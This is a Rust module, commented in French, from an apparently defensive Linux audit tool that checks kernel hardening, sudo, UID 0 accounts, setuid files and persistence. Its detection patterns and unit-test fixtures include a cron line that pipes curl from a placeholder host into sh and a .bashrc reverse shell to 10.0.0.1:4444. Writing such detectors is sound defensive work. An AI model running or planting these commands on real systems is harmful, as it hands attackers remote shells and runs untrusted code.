//! Contrôles avancés Linux : durcissement du noyau, droits, sudo, persistance. Tout est lu sans droits particuliers ;
//! ce que seul root peut voir (sudoers) est « Non vérifié ».

use super::host::Host;
use super::{Finding, Level};

const SYSCTLS: &[(&str, &str, Level, &str, &str)] = &[
    ("net/ipv4/tcp_syncookies", "1", Level::Low, "Protection contre l'inondation SYN (SYN cookies)", "sysctl -w net.ipv4.tcp_syncookies=1"),
    ("net/ipv4/conf/all/accept_redirects", "0", Level::Low, "Redirections ICMP acceptées", "sysctl -w net.ipv4.conf.all.accept_redirects=0 (et net.ipv6.conf.all.accept_redirects=0)"),
    ("net/ipv4/conf/all/accept_source_route", "0", Level::Low, "Routage par la source accepté", "sysctl -w net.ipv4.conf.all.accept_source_route=0"),
    ("net/ipv4/conf/all/rp_filter", "1", Level::Low, "Filtrage du chemin inverse (rp_filter)", "sysctl -w net.ipv4.conf.all.rp_filter=1"),
    ("net/ipv4/icmp_echo_ignore_broadcasts", "1", Level::Low, "Réponse aux pings de diffusion (attaque Smurf)", "sysctl -w net.ipv4.icmp_echo_ignore_broadcasts=1"),
    ("kernel/kptr_restrict", "1", Level::Medium, "Adresses du noyau visibles", "sysctl -w kernel.kptr_restrict=2"),
    ("kernel/dmesg_restrict", "1", Level::Low, "Journal du noyau lisible par tous", "sysctl -w kernel.dmesg_restrict=1"),
    ("fs/protected_symlinks", "1", Level::Medium, "Protection des liens symboliques", "sysctl -w fs.protected_symlinks=1"),
    ("fs/protected_hardlinks", "1", Level::Medium, "Protection des liens physiques", "sysctl -w fs.protected_hardlinks=1"),
    ("fs/suid_dumpable", "0", Level::Low, "Vidage mémoire des programmes setuid", "sysctl -w fs.suid_dumpable=0"),
];

/// Contrôles approfondis de Linux : réglages du noyau, routage, ptrace, AppArmor/SELinux, sudo, comptes UID 0, programmes setuid, fichiers modifiables par tous, persistance et droits du dossier personnel.
pub fn checks(host: &dyn Host) -> Vec<Finding> {
    let mut out = Vec::new();
    out.extend(sysctl(host));
    out.push(ip_forward(host));
    out.push(ptrace(host));
    out.extend(mandatory_access(host));
    out.extend(sudo(host));
    out.extend(uid_zero(host));
    out.extend(suid(host));
    out.extend(world_writable(host));
    out.extend(persistence(host));
    out.extend(home_permissions(host));
    out
}

/// Compare les réglages réseau et noyau (`/proc/sys`) aux valeurs recommandées et regroupe les écarts en un seul constat.
fn sysctl(host: &dyn Host) -> Vec<Finding> {
    let mut bad = Vec::new();
    let mut read = 0;
    let mut level = Level::Low;
    let mut fixes = Vec::new();
    for (path, want, lvl, label, fix) in SYSCTLS {
        let Some(v) = host.read(&format!("/proc/sys/{path}")) else { continue };
        read += 1;
        let v = v.trim();
        // kptr_restrict : 1 ou 2 conviennent ; les autres réglages attendent la valeur exacte.
        let good = if *path == "kernel/kptr_restrict" { v == "1" || v == "2" } else { v == *want };
        if !good {
            bad.push(*label);
            fixes.push(*fix);
            if lvl < &level {
                level = *lvl;
            }
        }
    }
    if read == 0 {
        return vec![Finding::unknown("Réglages réseau et noyau (sysctl)", "/proc/sys illisible.")];
    }
    if bad.is_empty() {
        vec![Finding::ok("Réglages réseau et noyau (sysctl)", &format!("{read} réglage(s) de durcissement conformes."))]
    } else {
        vec![Finding::new(level, "Réglages réseau et noyau à durcir", &format!("{} réglage(s) faibles : {}.", bad.len(), bad.join(" ; ")), &format!("En root, puis à rendre permanent dans /etc/sysctl.d/99-durcissement.conf : {}.", fixes.join(" ; ")))]
    }
}

/// Vérifie si la machine fait suivre les paquets d'un réseau à un autre (normal pour un routeur ou un VPN).
fn ip_forward(host: &dyn Host) -> Finding {
    let title = "Routage IP (ip_forward)";
    match host.read("/proc/sys/net/ipv4/ip_forward").map(|s| s.trim().to_string()).as_deref() {
        Some("1") => Finding::new(Level::Low, title, "Cette machine fait suivre les paquets d'un réseau à un autre : normal pour un routeur, un VPN ou Docker, inutile sinon.", "Si vous n'en avez pas l'usage : sysctl -w net.ipv4.ip_forward=0"),
        Some(_) => Finding::ok(title, "Désactivé."),
        None => Finding::unknown(title, "Réglage illisible."),
    }
}

/// Vérifie que Yama limite l'examen de la mémoire d'un programme par un autre (`ptrace_scope`).
fn ptrace(host: &dyn Host) -> Finding {
    let title = "Espionnage entre processus (ptrace)";
    match host.read("/proc/sys/kernel/yama/ptrace_scope").map(|s| s.trim().to_string()).as_deref() {
        Some("0") => Finding::new(Level::Medium, title, "Tout programme peut examiner la mémoire des autres programmes de l'utilisateur (ptrace_scope = 0) : un logiciel malveillant y lit mots de passe et clés.", "sysctl -w kernel.yama.ptrace_scope=1, à rendre permanent dans /etc/sysctl.d/."),
        Some(_) => Finding::ok(title, "Limité par le module Yama."),
        None => Finding::unknown(title, "Module Yama non disponible."),
    }
}

/// Vérifie qu'AppArmor ou SELinux confine les programmes.
fn mandatory_access(host: &dyn Host) -> Option<Finding> {
    let title = "Confinement des programmes (AppArmor / SELinux)";
    let apparmor = host.read("/sys/module/apparmor/parameters/enabled").is_some_and(|s| s.trim() == "Y");
    let selinux = host.read("/sys/fs/selinux/enforce").map(|s| s.trim().to_string());
    if apparmor || selinux.as_deref() == Some("1") {
        return Some(Finding::ok(title, if apparmor { "AppArmor actif." } else { "SELinux en mode enforcing." }));
    }
    if selinux.as_deref() == Some("0") {
        return Some(Finding::new(Level::Medium, title, "SELinux est installé mais en mode permissif : il signale sans bloquer.", "sudo setenforce 1, puis SELINUX=enforcing dans /etc/selinux/config."));
    }
    if host.read("/proc/self/status").is_none() && host.read("/sys/module/apparmor/parameters/enabled").is_none() {
        return None;
    }
    Some(Finding::new(Level::Low, title, "Ni AppArmor ni SELinux n'est actif : un programme compromis n'est pas confiné.", "Debian/Ubuntu : sudo apt install apparmor apparmor-utils et activez-le dans les paramètres du noyau ; Fedora : SELinux est livré actif."))
}

/// Cherche les droits sudo accordés sans mot de passe (`NOPASSWD`) dans `/etc/sudoers` et `sudoers.d`.
fn sudo(host: &dyn Host) -> Vec<Finding> {
    let title = "Droits sudo sans mot de passe";
    let mut texts = Vec::new();
    let mut readable = false;
    if let Some(t) = host.read("/etc/sudoers") {
        readable = true;
        texts.push(("/etc/sudoers".to_string(), t));
    }
    for name in host.list("/etc/sudoers.d") {
        if let Some(t) = host.read(&format!("/etc/sudoers.d/{name}")) {
            readable = true;
            texts.push((format!("/etc/sudoers.d/{name}"), t));
        }
    }
    if !readable {
        return vec![Finding::unknown(title, "Les règles sudo ne sont lisibles que par root : relancez l'audit en administrateur.")];
    }
    let mut risky = Vec::new();
    for (file, text) in &texts {
        for line in text.lines().map(str::trim).filter(|l| !l.starts_with('#') && !l.is_empty()) {
            if line.contains("NOPASSWD") && line.contains("ALL") && !line.starts_with("Defaults") {
                risky.push(format!("{file} : {}", line.split_whitespace().collect::<Vec<_>>().join(" ")));
            }
        }
    }
    if risky.is_empty() {
        vec![Finding::ok(title, "Aucune règle donnant tous les droits sans mot de passe.")]
    } else {
        vec![Finding::new(Level::High, title, &format!("Règle(s) : {}. Tout programme lancé par ce compte devient root sans rien demander.", risky.join(" ; ")), "Ouvrez avec sudo visudo -f <fichier> et retirez NOPASSWD, ou limitez la règle à des commandes précises.")]
    }
}

/// Cherche les comptes autres que root qui ont l'identifiant 0, donc tous les droits.
fn uid_zero(host: &dyn Host) -> Option<Finding> {
    let passwd = host.read("/etc/passwd")?;
    let extra: Vec<&str> = passwd.lines().filter_map(|l| { let f: Vec<&str> = l.split(':').collect(); (f.get(2) == Some(&"0") && f.first() != Some(&"root")).then(|| f[0]) }).collect();
    Some(if extra.is_empty() {
        Finding::ok("Comptes avec les droits de root (UID 0)", "Seul root a l'UID 0.")
    } else {
        Finding::new(Level::Critical, "Compte caché avec les droits de root", &format!("Compte(s) autre(s) que root ayant l'UID 0 : {}. C'est une porte dérobée classique.", extra.join(", ")), "Si vous ne l'avez pas créé : verrouillez-le (sudo usermod -L <compte>), supprimez-le, puis faites analyser la machine, elle est probablement compromise.")
    })
}

/// Programmes setuid courants et attendus (nom de fichier seul).
const KNOWN_SUID: &[&str] = &["sudo", "su", "passwd", "chsh", "chfn", "gpasswd", "newgrp", "mount", "umount", "ping", "ping6", "pkexec", "fusermount", "fusermount3", "ssh-keysign", "unix_chkpwd", "pam_timestamp_check", "dbus-daemon-launch-helper", "chage", "expiry", "crontab", "at", "newuidmap", "newgidmap", "traceroute6.iputils", "mount.nfs", "polkit-agent-helper-1", "Xorg.wrap", "snap-confine", "vmware-user-suid-wrapper", "ksu", "staprun", "userhelper", "mtr-packet", "bwrap", "doas", "sg", "ntfs-3g", "mount.cifs", "unix2_chkpwd", "pt_chown", "lppasswd", "ssh-agent", "kismet_capture", "ubuntu-core-launcher", "VBoxHeadless", "VBoxSDL", "VirtualBoxVM", "VBoxNetAdpCtl", "VBoxNetDHCP", "VBoxNetNAT", "VBoxVolInfo"];

/// Cherche les programmes setuid inattendus (hors liste de programmes courants) dans les dossiers usuels.
fn suid(host: &dyn Host) -> Option<Finding> {
    let out = host.run("find", &["/usr", "/bin", "/sbin", "/opt", "/home", "/tmp", "/var/tmp", "-xdev", "-type", "f", "-perm", "-4000"])?;
    let odd: Vec<&str> = out.lines().map(str::trim).filter(|p| !p.is_empty()).filter(|p| { let name = p.rsplit('/').next().unwrap_or(p); !KNOWN_SUID.contains(&name) || p.starts_with("/tmp") || p.starts_with("/home") || p.starts_with("/var/tmp") }).collect();
    Some(if odd.is_empty() {
        Finding::ok("Programmes setuid inattendus", "Uniquement des programmes setuid courants.")
    } else {
        let dangerous = odd.iter().any(|p| p.starts_with("/tmp") || p.starts_with("/home") || p.starts_with("/var/tmp"));
        Finding::new(if dangerous { Level::Critical } else { Level::Medium }, "Programmes setuid inattendus", &format!("{} programme(s) s'exécutent avec les droits de leur propriétaire (souvent root) : {}.{}", odd.len(), odd.iter().take(6).copied().collect::<Vec<_>>().join(", "), if dangerous { " Certains sont dans un dossier utilisateur ou temporaire : c'est typique d'une élévation de privilèges." } else { "" }), "Pour chacun : dpkg -S <chemin> (ou rpm -qf) pour savoir quel paquet l'a installé. Si aucun : sudo chmod u-s <chemin> et analysez-le. Retirez le bit setuid des programmes inutiles.")
    })
}

/// Cherche les fichiers système modifiables par tous les utilisateurs.
fn world_writable(host: &dyn Host) -> Option<Finding> {
    let out = host.run("find", &["/etc", "/usr/local/bin", "/usr/local/sbin", "/usr/bin", "/usr/sbin", "-xdev", "-type", "f", "-perm", "-0002"])?;
    let files: Vec<&str> = out.lines().map(str::trim).filter(|l| !l.is_empty()).collect();
    Some(if files.is_empty() {
        Finding::ok("Fichiers système modifiables par tous", "Aucun dans /etc ni dans les dossiers de programmes.")
    } else {
        Finding::new(Level::High, "Fichiers système modifiables par tous", &format!("{} fichier(s) que n'importe quel utilisateur peut modifier : {}. Un simple compte peut y glisser du code exécuté par root.", files.len(), files.iter().take(5).copied().collect::<Vec<_>>().join(", ")), "En root : chmod o-w <fichier> pour chacun, puis vérifiez qu'ils n'ont pas été altérés (dpkg -V / rpm -Va).")
    })
}

/// Cherche les traces de persistance : `ld.so.preload`, tâches cron suspectes, lancements automatiques et scripts de session.
fn persistence(host: &dyn Host) -> Vec<Finding> {
    let mut out = Vec::new();
    if let Some(t) = host.read("/etc/ld.so.preload") {
        let libs: Vec<&str> = t.lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#')).collect();
        if !libs.is_empty() {
            out.push(Finding::new(Level::Critical, "Bibliothèque préchargée dans tous les programmes", &format!("/etc/ld.so.preload charge : {}. C'est la technique des rootkits pour se cacher et espionner tous les programmes.", libs.join(", ")), "Si vous ne l'avez pas voulu : videz ce fichier, redémarrez, et faites analyser la machine (chkrootkit, rkhunter) ; réinstallez en cas de doute."));
        }
    }
    let mut bad = Vec::new();
    let mut files = vec!["/etc/crontab".to_string()];
    for dir in ["/etc/cron.d", "/var/spool/cron", "/var/spool/cron/crontabs"] {
        for n in host.list(dir) {
            files.push(format!("{dir}/{n}"));
        }
    }
    for f in &files {
        let Some(text) = host.read(f) else { continue };
        for line in text.lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#')) {
            let l = line.to_lowercase();
            let net = (l.contains("curl ") || l.contains("wget ")) && (l.contains("| sh") || l.contains("|sh") || l.contains("| bash") || l.contains("|bash"));
            let odd = l.contains("/tmp/") || l.contains("/dev/shm") || l.contains("/dev/tcp/") || l.contains("base64 -d") || l.contains("nc -e");
            if net || odd {
                bad.push(format!("{f} : {}", line.chars().take(80).collect::<String>()));
            }
        }
    }
    if !bad.is_empty() {
        out.push(Finding::new(Level::High, "Tâches cron suspectes", &format!("{} tâche(s) planifiée(s) : {}.", bad.len(), bad.iter().take(3).cloned().collect::<Vec<_>>().join(" ; ")), "Éditez la table concernée (crontab -e ou le fichier de /etc/cron.d), retirez la ligne, et cherchez le programme qui l'a ajoutée."));
    }
    let mut autostart = Vec::new();
    if let Some(home) = host.home() {
        for n in host.list(&format!("{home}/.config/autostart")) {
            if let Some(t) = host.read(&format!("{home}/.config/autostart/{n}")) {
                let l = t.to_lowercase();
                if l.lines().any(|x| x.starts_with("exec=") && (x.contains("/tmp/") || x.contains("curl ") || x.contains("wget ") || x.contains("base64") || x.contains("/dev/shm") || x.contains("nc -e") || x.contains("bash -c"))) {
                    autostart.push(n);
                }
            }
        }
        for rc in [".bashrc", ".profile", ".zshrc", ".bash_profile"] {
            if let Some(t) = host.read(&format!("{home}/{rc}")) {
                let l = t.to_lowercase();
                if l.lines().any(|x| { let x = x.trim(); !x.starts_with('#') && (x.contains("/dev/tcp/") || (x.contains("curl ") || x.contains("wget ")) && (x.contains("| sh") || x.contains("|sh") || x.contains("| bash") || x.contains("|bash")) || x.contains("base64 -d") && x.contains("| sh")) }) {
                    autostart.push(rc.to_string());
                }
            }
        }
    }
    if !autostart.is_empty() {
        out.push(Finding::new(Level::High, "Lancement automatique suspect dans votre session", &format!("Fichier(s) exécutés à l'ouverture de session : {}. Ils téléchargent, décodent ou ouvrent une connexion distante.", autostart.join(", ")), "Ouvrez chaque fichier, supprimez les lignes que vous n'avez pas écrites, puis changez vos mots de passe et vérifiez ~/.ssh/authorized_keys."));
    }
    out
}

/// Vérifie que le dossier personnel n'est pas ouvert en écriture, ni en lecture, aux autres utilisateurs.
fn home_permissions(host: &dyn Host) -> Option<Finding> {
    let home = host.home()?;
    let mode = host.mode(&home)?;
    let title = "Droits du dossier personnel";
    Some(if mode & 0o002 != 0 {
        Finding::new(Level::High, title, &format!("Votre dossier personnel est modifiable par tous (droits {mode:o})."), "chmod o-w ~ (et idéalement chmod 750 ~)")
    } else if mode & 0o005 != 0 {
        Finding::new(Level::Low, title, &format!("Votre dossier personnel est lisible par les autres utilisateurs (droits {mode:o})."), "chmod 750 ~ si la machine est partagée.")
    } else {
        Finding::ok(title, &format!("Réservé à votre compte (droits {mode:o})."))
    })
}

#[cfg(test)]
mod tests {
    use super::super::host::FakeHost;
    use super::*;

    fn find<'a>(f: &'a [Finding], title: &str) -> &'a Finding {
        f.iter().find(|x| x.title.starts_with(title)).unwrap_or_else(|| panic!("{title} : {:?}", f.iter().map(|x| &x.title).collect::<Vec<_>>()))
    }

    fn hardened() -> FakeHost {
        let mut h = FakeHost::linux_good();
        for (p, w, ..) in SYSCTLS {
            h.files.insert(format!("/proc/sys/{p}"), format!("{w}\n"));
        }
        h.files.insert("/proc/sys/net/ipv4/ip_forward".into(), "0\n".into());
        h.files.insert("/proc/sys/kernel/yama/ptrace_scope".into(), "1\n".into());
        h.files.insert("/sys/module/apparmor/parameters/enabled".into(), "Y\n".into());
        h.files.insert("/etc/sudoers".into(), "root ALL=(ALL:ALL) ALL\n%sudo ALL=(ALL:ALL) ALL\n".into());
        h.files.insert("/etc/passwd".into(), "root:x:0:0::/root:/bin/bash\nbob:x:1000:1000::/home/bob:/bin/bash\n".into());
        h.commands.insert("find".into(), String::new());
        h.modes.insert("/home/eliot".into(), 0o750);
        h
    }

    #[test]
    fn a_hardened_machine_is_conform() {
        let f = checks(&hardened());
        for x in &f {
            assert_eq!(x.level, Level::Ok, "{} : {}", x.title, x.detail);
        }
        assert!(f.len() >= 8);
    }

    #[test]
    fn weak_kernel_settings_are_listed_with_one_fix_line() {
        let mut h = hardened();
        h.files.insert("/proc/sys/net/ipv4/conf/all/accept_redirects".into(), "1\n".into());
        h.files.insert("/proc/sys/kernel/kptr_restrict".into(), "0\n".into());
        h.files.insert("/proc/sys/net/ipv4/ip_forward".into(), "1\n".into());
        h.files.insert("/proc/sys/kernel/yama/ptrace_scope".into(), "0\n".into());
        let f = checks(&h);
        let s = find(&f, "Réglages réseau et noyau à durcir");
        assert_eq!(s.level, Level::Medium);
        assert!(s.detail.contains("Redirections") && s.fix.contains("kptr_restrict=2"));
        assert_eq!(find(&f, "Routage IP").level, Level::Low);
        assert_eq!(find(&f, "Espionnage entre processus").level, Level::Medium);
    }

    #[test]
    fn sudo_uid0_suid_and_writable_files() {
        let mut h = hardened();
        h.files.insert("/etc/sudoers.d/90-cloud".into(), "bob ALL=(ALL) NOPASSWD:ALL\n".into());
        h.files.insert("/etc/passwd".into(), "root:x:0:0::/root:/bin/bash\ntoor:x:0:0::/root:/bin/sh\n".into());
        h.commands.insert("find".into(), "/usr/bin/sudo\n/usr/bin/passwd\n/usr/bin/pkexec\n/usr/local/bin/helper\n".into());
        let f = checks(&h);
        assert_eq!(find(&f, "Droits sudo").level, Level::High);
        let uid = find(&f, "Compte caché");
        assert_eq!(uid.level, Level::Critical);
        assert!(uid.detail.contains("toor"));
        let suid = find(&f, "Programmes setuid inattendus");
        assert_eq!(suid.level, Level::Medium);
        assert!(suid.detail.contains("helper") && !suid.detail.contains("/usr/bin/sudo"));
        let mut h2 = hardened();
        h2.commands.insert("find".into(), "/tmp/.x/rootme\n".into());
        assert_eq!(find(&checks(&h2), "Programmes setuid inattendus").level, Level::Critical);
    }

    #[test]
    fn unreadable_sudoers_is_unverified_not_conform() {
        let mut h = hardened();
        h.files.remove("/etc/sudoers");
        assert_eq!(find(&checks(&h), "Droits sudo").level, Level::Unknown);
    }

    #[test]
    fn persistence_traces_are_found() {
        let mut h = hardened();
        h.files.insert("/etc/ld.so.preload".into(), "/usr/lib/libhide.so\n".into());
        h.files.insert("/etc/cron.d/update".into(), "*/5 * * * * root curl -s http://x.example/a | sh\n".into());
        h.files.insert("/home/eliot/.bashrc".into(), "# normal\nalias ll='ls -l'\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n".into());
        let f = checks(&h);
        assert_eq!(find(&f, "Bibliothèque préchargée").level, Level::Critical);
        assert_eq!(find(&f, "Tâches cron suspectes").level, Level::High);
        assert!(find(&f, "Lancement automatique suspect").detail.contains(".bashrc"));
        let mut clean = hardened();
        clean.files.insert("/etc/cron.d/backup".into(), "0 3 * * * root /usr/local/bin/backup.sh\n".into());
        clean.files.insert("/home/eliot/.bashrc".into(), "alias ll='ls -l'\n".into());
        assert!(checks(&clean).iter().all(|x| x.level == Level::Ok));
    }

    #[test]
    fn selinux_permissive_and_open_home() {
        let mut h = hardened();
        h.files.remove("/sys/module/apparmor/parameters/enabled");
        h.files.insert("/sys/fs/selinux/enforce".into(), "0\n".into());
        h.modes.insert("/home/eliot".into(), 0o777);
        h.commands.insert("find".into(), "/etc/cron.hourly/x\n".into());
        let f = checks(&h);
        assert_eq!(find(&f, "Confinement").level, Level::Medium);
        assert_eq!(find(&f, "Droits du dossier personnel").level, Level::High);
        assert_eq!(find(&f, "Fichiers système modifiables").level, Level::High);
    }

    #[test]
    fn every_problem_has_a_fix() {
        let mut h = FakeHost::linux_bad();
        h.files.insert("/etc/ld.so.preload".into(), "/x.so\n".into());
        h.files.insert("/etc/sudoers".into(), "a ALL=(ALL) NOPASSWD: ALL\n".into());
        h.files.insert("/proc/sys/kernel/yama/ptrace_scope".into(), "0\n".into());
        h.files.insert("/proc/sys/net/ipv4/tcp_syncookies".into(), "0\n".into());
        h.commands.insert("find".into(), "/tmp/a\n".into());
        for x in checks(&h).iter().filter(|x| x.level < Level::Ok) {
            assert!(!x.fix.is_empty() && !x.detail.is_empty(), "{}", x.title);
        }
    }
}
